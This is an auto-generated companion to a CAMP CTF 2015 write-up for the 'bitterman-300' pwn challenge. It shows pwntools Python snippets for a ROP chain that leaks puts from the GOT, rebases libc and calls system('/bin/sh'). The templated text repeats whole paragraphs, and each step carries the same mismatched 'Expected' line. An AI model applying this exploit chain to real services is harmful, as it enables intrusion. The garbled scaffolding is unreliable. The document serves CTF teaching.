# CAMP CTF 2015: bitterman-300

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3A21776116D8D825`
> Repository: ctfs/write-ups-2015
> Original path: camp-ctf-2015/pwn/bitterman-300/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/camp-ctf-2015/pwn/bitterman-300/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Camp CTF 2015
**Difficulty:** 

## Description

Upon connecting, we are given a prompt which asks for the following items: Name Length of a message The message itself As per normal, let's try the low hanging fruit of throwing lots of data at each field to see if we get a crash. Turns out, if we say that we will send 1024 bytes and send 1024 bytes, we crash *shrug* (If there is time after the CTF, I'll go back and see what exactly caused the crash)

## Concept

Upon connecting, we are given a prompt which asks for the following items: Name Length of a message The message itself As per normal, let's try the low hanging fruit of throwing lots of data at each field to see if we get a crash. Turns out, if we say that we will send 1024 bytes and send 1024 bytes, we crash *shrug* (If there is time after the CTF, I'll go back and see what exactly caused the crash)

## Objective

Reproduce the documented solution for CAMP CTF 2015: bitterman-300 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploit
- Exploit (command 2)
- Exploit (command 3)

## Tools

python, pwntools

## Phases

### exploitation: Exploit

Because NX is turned on, we need to do some fancy ROP. Our ROP strategy is below: Leak a libc address via ROPing to puts() with puts as the parameter. This will return the address of puts in the libc the binary is using. We can calculate the libc base address since we were given their libc in the problem (leaked_libc_read_address - original_libc_from_challenge = base_libc_on_server) Call main so we can re-exploit with the knowledge of the libc base address. This ROP construction is here: Leaking

```python
from pwn import *

elf = ELF('./bitterman')
rop = ROP(elf)

rop.puts(elf.got['puts'])
rop.call(elf.symbols['main'])

print rop.dump()
```

**Expected:** return the address of puts in the libc the binary is using.

### exploitation: Exploit (command 2)

Because NX is turned on, we need to do some fancy ROP. Our ROP strategy is below: Leak a libc address via ROPing to puts() with puts as the parameter. This will return the address of puts in the libc the binary is using. We can calculate the libc base address since we were given their libc in the problem (leaked_libc_read_address - original_libc_from_challenge = base_libc_on_server) Call main so we can re-exploit with the knowledge of the libc base address. This ROP construction is here: Leaking

```python
# Be sure to add the zeros that we miss due to string read
# Grab the first 8 bytes of our output buffer
leaked_puts = r.recv()[:8].strip().ljust(8, '\x00')

# Convert to integer
leaked_puts = struct.unpack('Q', leaked_puts)[0]

# Rebase libc to the leaked offset
libc.address = leaked_puts - libc.symbols['puts']
```

**Expected:** return the address of puts in the libc the binary is using.

### exploitation: Exploit (command 3)

Because NX is turned on, we need to do some fancy ROP. Our ROP strategy is below: Leak a libc address via ROPing to puts() with puts as the parameter. This will return the address of puts in the libc the binary is using. We can calculate the libc base address since we were given their libc in the problem (leaked_libc_read_address - original_libc_from_challenge = base_libc_on_server) Call main so we can re-exploit with the knowledge of the libc base address. This ROP construction is here: Leaking

```python
# Create new ROP object with rebased libc
rop2 = ROP(libc)

# Call system('/bin/sh')
rop2.system(next(libc.search('/bin/sh\x00')))

print rop2.dump()
```

**Expected:** return the address of puts in the libc the binary is using.

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `camp-ctf-2015/pwn/bitterman-300/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/camp-ctf-2015/pwn/bitterman-300/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
